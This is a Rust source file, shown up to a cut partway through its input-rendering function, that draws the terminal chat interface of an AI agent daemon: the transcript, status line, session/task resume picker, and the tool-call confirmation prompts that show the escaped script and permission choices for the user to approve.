//! ratatui render for the chat TUI. Mutates only layout outputs: the wrap cache,
//! the last viewport height, the input's wrap width, and the confirmation
//! prompt's clamped scroll.

use std::iter;
use std::time::Instant;

use assistd_ipc::{
    ConfirmSource, ConfirmTerm, DocumentActivity, PermissionMode, PresenceState, TaskAllowance,
    TaskRunState, TurnStats, VoiceCaptureState,
};
use assistd_utils::terminal_text::escape_controls_single_line;
use chrono::{DateTime, Utc};
use ratatui::Frame;
use ratatui::layout::{Constraint, Layout, Rect};
use ratatui::style::{Modifier, Style};
use ratatui::text::{Line, Span, Text};
use ratatui::widgets::{Block, BorderType, Clear, Padding, Paragraph};
use ratatui_image::StatefulImage;
use textwrap::core::display_width;

use super::app::{
    AlwaysAllow, App, BranchListEntry, ChatMode, ConfirmChoice, ConfirmationPrompt,
    ConfirmationRequest, Panel, ResumePicker, ResumeTab, Suggestion,
};
use super::chip::ChipStyles;
use super::choice_list::ChoiceList;
use super::input::ShownInput;
use super::output::{OutputPane, ThumbnailSlot, banner_lines};
use super::selection::list_window;
use super::settings::{editor_window, place_cursor, render_settings};
use super::text::{hard_wrap, locate_cursor, wrap_input};
use super::text_editor::TextEditor;
use super::theme::Theme;

mod agents;
mod plan_mode;
mod question;
mod queue_status;
mod tasks;
mod wakeword;

const INPUT_PROMPT: &str = "> ";
const COMPLETION_POPUP_MAX_ROWS: u16 = 6;
/// Wrapped script rows a collapsed confirmation prompt shows, its
/// "more rows" marker included.
const CONFIRM_COLLAPSED_ROWS: usize = 8;
/// Confirmation prompt rows outside its body: the two borders.
const CONFIRM_BORDER_ROWS: usize = 2;
/// Transcript rows kept above the confirmation prompt however tall it is.
const TRANSCRIPT_MIN_ROWS: usize = 3;
const SCRIPT_INDENT: &str = "  ";
/// Columns between the longest label of a prompt's terms and their values.
const TERM_GAP: usize = 2;
/// Fewest rows a prompt's terms scroll in: one of them and the marker.
const TERMS_MIN_ROWS: usize = 2;
const YES_WITHHELD: &str = "Yes (PgDn to see all it allows first)";
const MESSAGE_PLACEHOLDER: &str = "No, and tell the agent (type what to do instead)";
/// Rows of a relay's task a confirmation prompt shows before cutting it.
const RELAY_TASK_ROWS: usize = 3;
const RULE: &str = "─";
/// Rows each `/resume` entry takes: its title and its details.
const RESUME_ENTRY_ROWS: usize = 2;
const RESUME_DETAIL_INDENT: &str = "    ";
const RESUME_HINT: &str =
    "type to search · Tab sessions/tasks · ↑/↓ select · Enter resume · Esc cancel";

pub(super) fn render(frame: &mut Frame<'_>, app: &mut App) {
    let [main_area, status_area] =
        Layout::vertical([Constraint::Min(0), Constraint::Length(1)]).areas(frame.area());
    let theme = app.theme();
    let prompted = app.confirmation.is_some() || app.question.is_some();
    match app.panel.as_mut().filter(|_| !prompted) {
        Some(Panel::Resume(picker)) => render_resume_picker(
            frame,
            main_area,
            picker,
            &app.model_name,
            Utc::now(),
            &theme,
        ),
        Some(Panel::WakeWord(panel)) => {
            wakeword::render_wake_word_panel(frame, main_area, panel, &theme);
        }
        Some(Panel::Settings(panel)) => render_settings(frame, main_area, panel),
        Some(Panel::Agents(panel)) => agents::render_agents_panel(frame, main_area, panel, &theme),
        Some(Panel::Tasks(panel)) => tasks::render_tasks_panel(frame, main_area, panel, &theme),
        None => render_chat(frame, main_area, app, &theme),
    }
    render_status_line(frame, status_area, app, &theme);
}

/// The transcript above the input line or the prompt the user must answer, the
/// completion popup over the transcript's bottom rows, then the permission-mode
/// line.
fn render_chat(frame: &mut Frame<'_>, area: Rect, app: &mut App, theme: &Theme) {
    let [chat_area, mode_area] =
        Layout::vertical([Constraint::Min(0), Constraint::Length(1)]).areas(area);
    let output_area = if let Some(prompt) = app.confirmation.as_mut() {
        render_confirmation_dock(frame, chat_area, prompt, theme)
    } else if let Some(prompt) = &app.question {
        question::render_question_dock(frame, chat_area, prompt, theme)
    } else if let Some(review) = &app.plan_review {
        plan_mode::render_plan_review_dock(frame, chat_area, review, theme)
    } else {
        let prompt_w = saturating_u16(INPUT_PROMPT.chars().count());
        app.input
            .set_wrap_width(chat_area.width.saturating_sub(prompt_w));
        render_input_dock(frame, chat_area, app, theme)
    };
    app.set_output_height(output_area.height);
    render_output(frame, output_area, app, theme);
    if app.confirmation.is_none() && app.question.is_none() && app.plan_review.is_none() {
        render_completion_popup(
            frame,
            output_area,
            app.completion_suggestions(),
            app.completion_selected(),
            theme,
        );
    }
    render_mode_line(frame, mode_area, app.mode, theme);
}

/// Draw the input line and its rules at the bottom of `area`, returning
/// the rows above them for the transcript.
fn render_input_dock(frame: &mut Frame<'_>, area: Rect, app: &App, theme: &Theme) -> Rect {
    let input = app.input.shown();
    let input_height = compute_input_height(area.width, area.height, &input.chipped.text);
    let [output_area, upper_rule_area, input_area, lower_rule_area] = Layout::vertical([
        Constraint::Min(3),
        Constraint::Length(1),
        Constraint::Length(input_height),
        Constraint::Length(1),
    ])
    .areas(area);
    render_rule(frame, upper_rule_area, theme);
    render_input(frame, input_area, &input, theme);
    render_rule(frame, lower_rule_area, theme);
    output_area
}

/// The `/resume` list in place of the transcript, under the transcript's
/// banner: the tabs, the search box, the tab's matching entries and a count.
fn render_resume_picker(
    frame: &mut Frame<'_>,
    area: Rect,
    picker: &ResumePicker,
    model_name: &str,
    now: DateTime<Utc>,
    theme: &Theme,
) {
    let banner = banner_lines(model_name, area.width, theme);
    let [
        banner_area,
        tabs_area,
        search_area,
        _,
        list_area,
        count_area,
    ] = Layout::vertical([
        Constraint::Length(saturating_u16(banner.len())),
        Constraint::Length(1),
        Constraint::Length(3),
        Constraint::Length(1),
        Constraint::Min(0),
        Constraint::Length(1),
    ])
    .areas(area);
    frame.render_widget(Paragraph::new(Text::from(banner)), banner_area);
    frame.render_widget(Paragraph::new(resume_tabs(picker.tab(), theme)), tabs_area);
    render_resume_search(frame, search_area, picker.query(), theme);
    let matches = picker.matches();
    render_resume_list(frame, list_area, &matches, picker.selected(), now, theme);
    let count = Span::styled(
        format!("{} of {}", matches.len(), picker.total()),
        theme.meta_style(),
    );
    frame.render_widget(Paragraph::new(count), count_area);
}

/// `Sessions  Tasks`, the tab on screen picked out.
fn resume_tabs(shown: ResumeTab, theme: &Theme) -> Line<'static> {
    let tab = |tab: ResumeTab, label: &'static str| {
        let style = if tab == shown {
            theme.title_style()
        } else {
            theme.meta_style()
        };
        Span::styled(label, style)
    };
    Line::from(vec![
        tab(ResumeTab::Sessions, " Sessions "),
        Span::raw(" "),
        tab(ResumeTab::Tasks, " Tasks "),
    ])
}

/// The search query in a rounded box, scrolled to keep its cursor in view.
fn render_resume_search(frame: &mut Frame<'_>, area: Rect, query: &TextEditor, theme: &Theme) {
    let block = Block::bordered()
        .border_type(BorderType::Rounded)
        .border_style(theme.rule_style())
        .padding(Padding::horizontal(1));
    let inner = block.inner(area);
    let (shown, cursor_column) = editor_window(query, usize::from(inner.width));
    let text = if shown.is_empty() {
        Span::styled("Search…", theme.meta_style())
    } else {
        Span::raw(shown)
    };
    frame.render_widget(Paragraph::new(text).block(block), area);
    place_cursor(frame, inner, 0, cursor_column);
}

/// The window of `matches` that keeps `selected` in view, or a note when
/// nothing matches.
fn render_resume_list(
    frame: &mut Frame<'_>,
    area: Rect,
    matches: &[&BranchListEntry],
    selected: usize,
    now: DateTime<Utc>,
    theme: &Theme,
) {
    if matches.is_empty() {
        let note = Span::styled("Nothing listed", theme.meta_style());
        frame.render_widget(Paragraph::new(note), area);
        return;
    }
    let visible = (usize::from(area.height) / RESUME_ENTRY_ROWS).max(1);
    let lines: Vec<Line<'static>> = list_window(selected, matches.len(), visible, 0)
        .flat_map(|index| resume_entry_rows(matches[index], index == selected, now, theme))
        .collect();
    frame.render_widget(Paragraph::new(Text::from(lines)), area);
}

/// The session title, or a task run's task name, behind a selection pointer,
/// then the run's outcome, when it was last active, its size and its branch.
fn resume_entry_rows(
    entry: &BranchListEntry,
    selected: bool,
    now: DateTime<Utc>,
    theme: &Theme,
) -> [Line<'static>; 2] {
    let title = entry
        .task_run
        .as_ref()
        .map(|run| run.task_name.as_str())
        .or(entry.session_title.as_deref())
        .map(str::trim)
        .filter(|t| !t.is_empty())
        .map_or_else(|| "Untitled".into(), escape_controls_single_line);
    let (pointer, title_style) = if selected {
        ("❯ ", theme.title_style())
    } else {
        ("  ", Style::default())
    };
    let mut title_row = vec![Span::styled(format!("{pointer}{title}"), title_style)];
    if entry.is_active() {
        title_row.push(Span::styled(" (current)", theme.meta_style()));
    }
    let detail = Span::styled(
        format!("{RESUME_DETAIL_INDENT}{}", resume_entry_details(entry, now)),
        theme.meta_style(),
    );
    [Line::from(title_row), Line::from(detail)]
}

/// `failed: timed out · 3h ago · 12 messages · fix (forked from main@4)`, the
/// outcome only for a task run.
fn resume_entry_details(entry: &BranchListEntry, now: DateTime<Utc>) -> String {
    let mut details: Vec<String> = entry
        .task_run
        .as_ref()
        .map(|run| run_outcome(&run.state))
        .into_iter()
        .collect();
    if let Some(last_active_at) = entry.last_active_at {
        let secs = (now - last_active_at).num_seconds().max(0).unsigned_abs();
        details.push(compact_age(secs));
    }
    details.push(match entry.message_count {
        1 => "1 message".to_string(),
        count => format!("{count} messages"),
    });
    let branch = escape_controls_single_line(&entry.name);
    details.push(
        match (entry.parent_branch_name.as_deref(), entry.fork_point_seq) {
            (Some(parent), Some(seq)) => format!(
                "{branch} (forked from {}@{seq})",
                escape_controls_single_line(parent)
            ),
            _ => branch.into_owned(),
        },
    );
    details.join(" · ")
}

/// A task run's state as its `/resume` entry shows it.
fn run_outcome(state: &TaskRunState) -> String {
    match state {
        TaskRunState::Queued => "queued".into(),
        TaskRunState::Running => "running".into(),
        TaskRunState::Suspended { .. } => "suspended".into(),
        TaskRunState::NeedsInput => "needs input".into(),
        TaskRunState::Succeeded => "succeeded".into(),
        TaskRunState::Failed { reason } => {
            format!("failed: {}", escape_controls_single_line(reason))
        }
        TaskRunState::Cancelled => "cancelled".into(),
    }
}

/// `just now`, `5m ago`, `3h ago`, `2d ago`.
fn compact_age(secs: u64) -> String {
    match secs {
        0..60 => "just now".to_string(),
        60..3600 => format!("{}m ago", secs / 60),
        3600..86_400 => format!("{}h ago", secs / 3600),
        _ => format!("{}d ago", secs / 86_400),
    }
}

/// Draw the suggestions over the bottom rows of `area`, clearing what
/// they cover.
fn render_completion_popup(
    frame: &mut Frame<'_>,
    area: Rect,
    suggestions: &[Suggestion],
    selected: usize,
    theme: &Theme,
) {
    let height = saturating_u16(suggestions.len())
        .min(COMPLETION_POPUP_MAX_ROWS)
        .min(area.height);
    if area.width == 0 || height == 0 {
        return;
    }
    let area = Rect {
        y: area.bottom() - height,
        height,
        ..area
    };
    let lines: Vec<Line<'_>> = list_window(selected, suggestions.len(), usize::from(height), 0)
        .map(|index| {
            let Suggestion { label, hint, .. } = &suggestions[index];
            let (style, hint_style) = if index == selected {
                (
                    theme.selection().add_modifier(Modifier::BOLD),
                    theme.selection(),
                )
            } else {
                (theme.accent_style(), theme.meta_style())
            };
            if hint.is_empty() {
                Line::from(Span::styled(format!(" {label}"), style))
            } else {
                Line::from(vec![
                    Span::styled(format!(" {label} "), style),
                    Span::styled(escape_controls_single_line(hint).into_owned(), hint_style),
                ])
            }
        })
        .collect();
    frame.render_widget(Clear, area);
    frame.render_widget(Paragraph::new(Text::from(lines)), area);
}

/// Draw the confirmation prompt at the bottom of `area` in place of the
/// input line, returning the rows above it for the transcript.
fn render_confirmation_dock(
    frame: &mut Frame<'_>,
    area: Rect,
    prompt: &mut ConfirmationPrompt,
    theme: &Theme,
) -> Rect {
    let width = usize::from(area.width.saturating_sub(2));
    let drawable_rows = usize::from(area.height).saturating_sub(CONFIRM_BORDER_ROWS);
    let max_body_rows = drawable_rows.saturating_sub(TRANSCRIPT_MIN_ROWS);
    let body = confirmation_body(prompt, width, max_body_rows, drawable_rows, theme);
    let tool = escape_controls_single_line(&prompt.request.tool);
    let accent = theme.warning_style();
    let title = match prompt.request.source {
        ConfirmSource::Main => format!(" Confirm {tool} "),
        ConfirmSource::Relay { run: None, .. } => format!(" Confirm {tool} for a relay sub-agent "),
        ConfirmSource::Relay { run: Some(run), .. } => {
            format!(" Confirm {tool} for a relay sub-agent of task run {run} ")
        }
        ConfirmSource::Task { run, .. } => format!(" Confirm {tool} for task run {run} "),
    };
    render_prompt_dock(frame, area, title, accent, body)
}

/// Draw `body` boxed under `title` at the bottom of `area`, returning the rows above it for
/// the transcript.
fn render_prompt_dock(
    frame: &mut Frame<'_>,
    area: Rect,
    title: String,
    accent: Style,
    body: Vec<Line<'static>>,
) -> Rect {
    let height = saturating_u16(body.len() + CONFIRM_BORDER_ROWS).min(area.height);
    let [output_area, dock_area] =
        Layout::vertical([Constraint::Min(0), Constraint::Length(height)]).areas(area);
    let block = Block::bordered()
        .border_type(BorderType::Rounded)
        .border_style(accent)
        .title(Span::styled(title, accent.add_modifier(Modifier::BOLD)));
    frame.render_widget(Paragraph::new(Text::from(body)).block(block), dock_area);
    output_area
}

/// Who asks when it is a relay, the reason, the terms and script, and the numbered
/// choices, in at most `max_rows` of the `drawable_rows` unless the least the terms and
/// script need would not fit. The reason gives way when terms would not fit under it.
fn confirmation_body(
    prompt: &mut ConfirmationPrompt,
    width: usize,
    max_rows: usize,
    drawable_rows: usize,
    theme: &Theme,
) -> Vec<Line<'static>> {
    let mut reason = indented_rows(
        "",
        &prompt.request.matched_pattern,
        Style::default().add_modifier(Modifier::BOLD),
        width,
    );
    reason.push(Line::default());
    let mut body = relay_source_rows(&prompt.request.source, width, theme);
    let rows_below = 2 + confirm_choice_rows(prompt, width, theme).len();
    let has_terms = !prompt.request.terms.is_empty();
    let least_rows = if has_terms { TERMS_MIN_ROWS } else { 1 };
    if !has_terms || body.len() + reason.len() + least_rows + rows_below <= max_rows {
        body.extend(reason);
    }
    let budget = max_rows
        .saturating_sub(body.len() + rows_below)
        .max(least_rows);
    let drawable = drawable_rows.saturating_sub(body.len());
    body.extend(detail_rows(prompt, width, budget, drawable, theme));
    body.push(Line::default());
    body.push(Line::from("Do you want to proceed?"));
    body.extend(confirm_choice_rows(prompt, width, theme));
    body
}

/// For a relay's prompt, a warning and the asking sub-agent's task in at most
/// [`RELAY_TASK_ROWS`] rows, then a row for the task of each sub-agent that called down
/// to it; nothing for the main agent's.
fn relay_source_rows(source: &ConfirmSource, width: usize, theme: &Theme) -> Vec<Line<'static>> {
    let ConfirmSource::Relay { tasks, .. } = source else {
        return Vec::new();
    };
    let Some((task, callers)) = tasks.split_last() else {
        return Vec::new();
    };
    let warning_style = theme.warning_style().add_modifier(Modifier::BOLD);
    let warning = "Asked by a relay sub-agent working from untrusted content. Its task:";
    let mut rows = indented_rows("", warning, warning_style, width);
    rows.extend(relay_task_rows(task, RELAY_TASK_ROWS, width));
    if !callers.is_empty() {
        let chain = "Started through sub-agents on these tasks, the main agent's first:";
        rows.extend(indented_rows("", chain, warning_style, width));
        for caller in callers {
            rows.extend(relay_task_rows(caller, 1, width));
        }
    }
    rows.push(Line::default());
    rows
}

/// A sub-agent's `task` in at most `max_rows` rows, with a row that marks the cut.
fn relay_task_rows(task: &str, max_rows: usize, width: usize) -> Vec<Line<'static>> {
    let task_style = Style::default().add_modifier(Modifier::ITALIC);
    let mut rows = indented_rows(SCRIPT_INDENT, task, task_style, width);
    if rows.len() > max_rows {
        rows.truncate(max_rows);
        rows.push(Line::from(Span::styled(
            format!("{SCRIPT_INDENT}…"),
            task_style,
        )));
    }
    rows
}

/// The terms, then the script, in at most `budget` rows, of which the first `drawable` reach
/// the screen: all the terms and the script's first few rows behind a marker while collapsed,
/// or a window at the prompt's scroll while expanded or when the terms alone do not fit.
/// Clamps the scroll to the last full window, and to the first term row not shown yet.
fn detail_rows(
    prompt: &mut ConfirmationPrompt,
    width: usize,
    budget: usize,
    drawable: usize,
    theme: &Theme,
) -> Vec<Line<'static>> {
    let mut rows = term_rows(&prompt.request.terms, width, theme);
    let term_count = rows.len();
    if term_count > 0 {
        rows.push(Line::default());
    }
    let rows_above_script = rows.len();
    let script_width = width.saturating_sub(SCRIPT_INDENT.len());
    let script = wrapped_script(&prompt.request.script, script_width);
    rows.extend(script.into_iter().map(script_line));
    let shown = if prompt.expanded {
        budget
    } else {
        budget.min(rows_above_script + CONFIRM_COLLAPSED_ROWS)
    };
    let window = if rows.len() <= shown {
        rows.len()
    } else {
        shown.saturating_sub(1)
    };
    let hidden = rows.len() - window;
    let scrolls = prompt.expanded || term_count > window;
    let unseen = prompt.terms_shown.first_unseen(width);
    prompt.scroll = if scrolls {
        prompt.scroll.min(hidden).min(unseen.unwrap_or(hidden))
    } else {
        0
    };
    let first = prompt.scroll;
    let drawn = first..first + window.min(drawable);
    prompt.terms_shown = prompt.terms_shown.after_drawing(drawn, term_count, width);
    if hidden == 0 {
        return rows;
    }
    let marker = if scrolls {
        let collapse = if prompt.expanded {
            " · Tab to collapse"
        } else {
            ""
        };
        format!(
            "rows {}–{} of {} · PgUp/PgDn to scroll{collapse}",
            first + 1,
            first + window,
            rows.len()
        )
    } else {
        format!("… +{hidden} more rows (Tab to expand)")
    };
    let mut lines: Vec<Line<'static>> = rows.into_iter().skip(first).take(window).collect();
    lines.push(Line::from(Span::styled(
        format!("{SCRIPT_INDENT}{marker}"),
        theme.warning_style(),
    )));
    lines
}

/// Each term's label in a column of its own, beside its values on rows of their own; no
/// value reaches the label column, however it wraps.
fn term_rows(terms: &[ConfirmTerm], width: usize, theme: &Theme) -> Vec<Line<'static>> {
    let longest_label = terms.iter().map(|term| display_width(&term.label)).max();
    let label_cols = longest_label.unwrap_or(0) + TERM_GAP;
    let value_cols = width.saturating_sub(label_cols);
    let mut rows = Vec::new();
    for term in terms {
        let values = if term.values.is_empty() {
            vec!["none".to_string()]
        } else {
            term.values
                .iter()
                .flat_map(|value| hard_wrap(&escape_controls_single_line(value), value_cols))
                .collect()
        };
        let labels = iter::once(term.label.as_str()).chain(iter::repeat(""));
        rows.extend(labels.zip(values).map(|(label, value)| {
            let label = Span::styled(format!("{label:<label_cols$}"), theme.accent_style());
            Line::from(vec![label, Span::raw(value)])
        }));
    }
    rows
}

/// Each script line hard-wrapped to `width`, with control and invisible
/// formatting characters escaped so the rows show exactly what will run.
fn wrapped_script(script: &str, width: usize) -> Vec<String> {
    script
        .split('\n')
        .flat_map(|line| hard_wrap(&escape_controls_single_line(line), width))
        .collect()
}

fn script_line(row: String) -> Line<'static> {
    Line::from(vec![Span::raw(SCRIPT_INDENT), Span::raw(row)])
}

/// The prompt's answers as numbered rows.
fn confirm_choice_rows(
    prompt: &ConfirmationPrompt,
    width: usize,
    theme: &Theme,
) -> Vec<Line<'static>> {
    choice_rows(&prompt.choices, width, theme, |choice| match choice {
        withheld if prompt.withholds(withheld) => YES_WITHHELD.to_string(),
        ConfirmChoice::Once => "Yes".to_string(),
        ConfirmChoice::Always => always_label(&prompt.request),
        ConfirmChoice::Deny => "No (Esc)".to_string(),
        ConfirmChoice::Tell => typed_label(
            prompt.choices.typed(),
            "No, and tell the agent",
            MESSAGE_PLACEHOLDER,
        ),
    })
}

/// One numbered row per choice, labelled by `label`, the selected one marked and highlighted.
fn choice_rows<C: Copy>(
    list: &ChoiceList<C>,
    width: usize,
    theme: &Theme,
    label: impl Fn(C) -> String,
) -> Vec<Line<'static>> {
    list.rows()
        .enumerate()
        .flat_map(|(index, (choice, selected))| {
            let (lead, style) = choice_lead(index, selected, theme);
            indented_rows(&lead, &label(choice), style, width)
        })
        .collect()
}

/// The marker and number before the choice at `index`, and the style of its row.
fn choice_lead(index: usize, selected: bool, theme: &Theme) -> (String, Style) {
    let (pointer, style) = if selected {
        ("❯", theme.title_style())
    } else {
        (" ", Style::default())
    };
    (format!("{pointer} {}. ", index + 1), style)
}

/// The row text is typed on: `typed` after `lead` with a cursor, or `placeholder` before
/// anything is typed.
fn typed_label(typed: &str, lead: &str, placeholder: &str) -> String {
    if typed.is_empty() {
        placeholder.to_string()
    } else {
        format!("{lead}: {typed}▏")
    }
}

/// What the "always" choice stops asking about, in the terms of the tool
/// that asked; for a paused task run, only its task stops asking.
fn always_label(request: &ConfirmationRequest) -> String {
    let names = match &request.always {
        None => return "Yes".to_string(),
        Some(AlwaysAllow::ForTask(TaskAllowance::WebHost { host })) => {
            return format!("Yes, and allow fetches from {host} for this task");
        }
        Some(AlwaysAllow::ForTask(TaskAllowance::AppWindows { app })) => {
            return format!(
                "Yes, and allow reading and acting in every window of {app} for this task"
            );
        }
        Some(AlwaysAllow::ForGood(names)) => names
            .iter()
            .map(|name| escape_controls_single_line(name))
            .collect::<Vec<_>>()
            .join(", "),
    };
    match request.tool.as_str() {
        "web" => format!("Yes, allow all fetches from {names}"),
        tool if tool.starts_with("mcp__") => format!("Yes, always allow {names}"),
        _ => format!("Yes, and don't ask again for {names}"),
    }
}

/// `lead` followed by `text` hard-wrapped to `width` columns, continuation
/// rows indented under the text, everything in `style`.
fn indented_rows(lead: &str, text: &str, style: Style, width: usize) -> Vec<Line<'static>> {
    let indent = display_width(lead);
    let text_width = width.saturating_sub(indent).max(1);
    hard_wrap(&escape_controls_single_line(text), text_width)
        .into_iter()
        .enumerate()
        .map(|(row, chunk)| {
            let lead = if row == 0 {
                lead.to_string()
            } else {
                " ".repeat(indent)
            };
            Line::from(Span::styled(format!("{lead}{chunk}"), style))
        })
        .collect()
}

/// The transcript, with a blank row and the generating row below it while
/// a reply is open.
fn render_output(frame: &mut Frame<'_>, area: Rect, app: &mut App, theme: &Theme) {
    if area.width == 0 || area.height == 0 {
        return;
    }
    let Some(started_at) = app.reply_started_at else {
        render_transcript(frame, area, &mut app.output, theme);
        return;
    };
    let [transcript_area, _, status_row] = Layout::vertical([
        Constraint::Min(0),
        Constraint::Length(1),
        Constraint::Length(1),
    ])
    .areas(area);
    render_generating_row(frame, status_row, app, started_at, theme);
    render_transcript(frame, transcript_area, &mut app.output, theme);
}

fn render_transcript(frame: &mut Frame<'_>, area: Rect, output: &mut OutputPane, theme: &Theme) {
    let slots = output.thumbnail_layout(area.width, theme);
    let (lines, viewport_top) = output.render_view(area.width, area.height, theme);
    for (line, row) in lines.iter().zip(area.rows()) {
        frame.render_widget(line, row);
    }
    render_thumbnails(frame, area, output, &slots, viewport_top);
}

/// Draw each thumbnail whose image rows sit wholly inside the viewport
/// starting at wrapped row `viewport_top`.
fn render_thumbnails(
    frame: &mut Frame<'_>,
    area: Rect,
    output: &mut OutputPane,
    slots: &[ThumbnailSlot],
    viewport_top: usize,
) {
    let viewport_bottom = viewport_top.saturating_add(usize::from(area.height));
    for slot in slots {
        let image_end = slot.row + usize::from(slot.size.height);
        if slot.row < viewport_top || image_end > viewport_bottom {
            continue;
        }
        let rect = Rect {
            x: area.x + slot.column,
            y: area.y + saturating_u16(slot.row - viewport_top),
            width: slot.size.width,
            height: slot.size.height,
        };
        if let Some(state) = output.thumbnail_protocol_mut(slot) {
            frame.render_stateful_widget(StatefulImage::default(), rect, state);
        }
    }
}

/// Spinner row for an open reply with its elapsed time, the turn's tokens,
/// the history's current size and its total including compacted
/// history, plus a warning when the daemon is about to compact history.
/// Says what the reply waits behind while its turn is queued.
fn render_generating_row(
    frame: &mut Frame<'_>,
    row: Rect,
    app: &App,
    started_at: Instant,
    theme: &Theme,
) {
    let elapsed = compact_duration(started_at.elapsed().as_secs());
    let sizes = app.tokens.context_tokens().zip(app.tokens.total_tokens());
    let progress = match (app.tokens.tokens(), sizes) {
        (0, _) => elapsed,
        (tokens, None) => format!("{elapsed} · {} tokens", compact_count(tokens)),
        (tokens, Some((context, total))) => format!(
            "{elapsed} · {} turn · {} context · {} total",
            compact_count(tokens),
            compact_count(context),
            compact_count(total)
        ),
    };
    let activity = match app.queued_behind {
        Some(behind) => format!("Waiting behind {behind} in the task queue…"),
        None => "Generating…".to_string(),
    };
    let mut spans = vec![Span::styled(
        format!("{} {activity} ({progress})", app.spinner_char()),
        theme.aside_style(),
    )];
    if app.compacting_soon {
        spans.push(Span::styled(
            " · compacting soon",
            theme.accent_style().add_modifier(Modifier::ITALIC),
        ));
    }
    frame.render_widget(Paragraph::new(Line::from(spans)), row);
}

/// `Worked for 1m 5s (1.2k tokens)`, closing a finished reply.
pub(super) fn turn_summary(stats: &TurnStats) -> String {
    let elapsed = compact_duration(stats.duration_ms / 1000);
    match stats.tokens {
        0 => format!("Worked for {elapsed}"),
        tokens => format!("Worked for {elapsed} ({} tokens)", compact_count(tokens)),
    }
}

/// `42s`, `3m 5s`, `1hr 3m 3s`: leading zero units are dropped.
pub(super) fn compact_duration(total_secs: u64) -> String {
    let (hours, mins, secs) = (total_secs / 3600, total_secs / 60 % 60, total_secs % 60);
    match (hours, mins) {
        (0, 0) => format!("{secs}s"),
        (0, _) => format!("{mins}m {secs}s"),
        _ => format!("{hours}hr {mins}m {secs}s"),
    }
}

/// `950`, `1.2k`, `34.5k`: one decimal place from a thousand up.
pub(super) fn compact_count(count: u64) -> String {
    if count < 1000 {
        count.to_string()
    } else {
        format!("{:.1}k", count as f64 / 1000.0)
    }
}

fn render_rule(frame: &mut Frame<'_>, area: Rect, theme: &Theme) {
    let rule = RULE.repeat(usize::from(area.width));
    frame.render_widget(Paragraph::new(Span::styled(rule, theme.rule_style())), area);
}

fn render_mode_line(frame: &mut Frame<'_>, area: Rect, mode: ChatMode, theme: &Theme) {
    let label = match mode {
        ChatMode::Act(PermissionMode::Manual) => "manual mode on",
        ChatMode::Act(PermissionMode::AcceptEdits) => "accept edits on",
        ChatMode::Act(PermissionMode::Auto) => "auto mode on",
        ChatMode::Plan => "plan mode on",
    };
    let line = Span::styled(format!("{label} (shift+tab)"), theme.accent_style());
    frame.render_widget(Paragraph::new(line), area);
}

/// An unreachable daemon, voice capture, a model that is not active, staged attachments,
/// tasks needing input and running, then a notice, the scroll position or the interrupt
/// hint, left-aligned and gray but for warnings.
fn render_status_line(frame: &mut Frame<'_>, area: Rect, app: &App, theme: &Theme) {
    let text_style = theme.meta_style();
    let warning_style = theme.warning_style().add_modifier(Modifier::BOLD);
    let offline = (!app.daemon_reachable).then(|| ("daemon offline".to_string(), warning_style));
    let queue = app
        .task_queue()
        .map_or_default(queue_status::queue_segments);
    let queue = queue.into_iter().map(|segment| {
        let style = if segment.needs_input {
            warning_style
        } else {
            text_style
        };
        (segment.text, style)
    });
    let segments = offline
        .into_iter()
        .chain(
            status_segments(app)
                .into_iter()
                .map(|text| (text, text_style)),
        )
        .chain(queue)
        .chain(status_hint(app).map(|text| (text, text_style)));
    let mut spans = Vec::new();
    for (text, style) in segments {
        if !spans.is_empty() {
            spans.push(Span::styled(" · ", theme.rule_style()));
        }
        spans.push(Span::styled(text, style));
    }
    frame.render_widget(Paragraph::new(Line::from(spans)), area);
}

fn status_segments(app: &App) -> Vec<String> {
    let mut segments = Vec::new();
    if let Some(label) = voice_indicator(app.listening) {
        segments.push(format!("{} {label}", app.spinner_char()));
    }
    if app.wake_word_heard {
        segments.push(format!("{} Listening…", app.spinner_char()));
    }
    match app.presence_state {
        None | Some(PresenceState::Active) => {}
        Some(PresenceState::Downloading(progress)) => {
            segments.push(format!("downloading model: {progress}"));
        }
        Some(state) => segments.push(format!("model is {}", state.as_str())),
    }
    segments.extend(document_indicator(&app.document_activity));
    segments
}

fn status_hint(app: &App) -> Option<String> {
    if app.confirmation.is_some() {
        return Some("↑/↓ select · Enter confirm · Esc deny".to_string());
    }
    if let Some(prompt) = &app.question {
        return Some(question::question_hint(prompt).to_string());
    }
    if let Some(notice) = app.notice() {
        return Some(notice.to_string());
    }
    match app.shown_panel() {
        Some(Panel::Resume(_)) => Some(RESUME_HINT.to_string()),
        Some(Panel::WakeWord(panel)) => Some(wakeword::wake_word_hint(&panel.view).to_string()),
        Some(Panel::Agents(panel)) => Some(agents::agents_panel_hint(panel).to_string()),
        Some(Panel::Tasks(panel)) => Some(tasks::tasks_panel_hint(panel).to_string()),
        Some(Panel::Settings(_)) | None => chat_hint(app),
    }
}

fn chat_hint(app: &App) -> Option<String> {
    if app.output.scroll_offset() > 0 {
        Some(format!("↑{} · PgDn to follow", app.output.scroll_offset()))
    } else if app.generating() {
        Some("Esc to interrupt".to_string())
    } else {
        None
    }
}

/// The pass under way, else the chunks left to embed; nothing while the index is idle.
fn document_indicator(activity: &DocumentActivity) -> Option<String> {
    match (&activity.indexing, activity.unembedded_chunks) {
        (Some(_), _) => Some("indexing documents".to_string()),
        (None, 0) => None,
        (None, 1) => Some("1 document chunk to embed".to_string()),
        (None, chunks) => Some(format!("{chunks} document chunks to embed")),
    }
}

fn voice_indicator(s: VoiceCaptureState) -> Option<&'static str> {
    match s {
        VoiceCaptureState::Idle => None,
        VoiceCaptureState::Recording => Some("Listening…"),
        VoiceCaptureState::Transcribing => Some("transcribing…"),
    }
}

fn render_input(frame: &mut Frame<'_>, area: Rect, input: &ShownInput, theme: &Theme) {
    if area.width == 0 || area.height == 0 {
        return;
    }
    let prompt_w = saturating_u16(INPUT_PROMPT.chars().count());
    let text = &input.chipped.text;
    let chars: Vec<char> = text.chars().collect();
    let char_offsets: Vec<usize> = text
        .char_indices()
        .map(|(offset, _)| offset)
        .chain([text.len()])
        .collect();
    let rows = wrap_input(&chars, prompt_w, area.width);
    let (cursor_row, cursor_column) = locate_cursor(&chars, &rows, input.cursor_chars);
    let window = list_window(cursor_row, rows.len(), usize::from(area.height), 0);
    let first_shown = window.start;
    let styles = ChipStyles::among(Style::default(), theme);

    let lines: Vec<Line<'_>> = window
        .map(|row_index| {
            let (start, end) = rows[row_index];
            let lead = if row_index == 0 {
                INPUT_PROMPT.to_owned()
            } else {
                " ".repeat(usize::from(prompt_w))
            };
            let mut spans = vec![Span::raw(lead)];
            let row = char_offsets[start]..char_offsets[end];
            spans.extend(input.chipped.row_spans(row, styles));
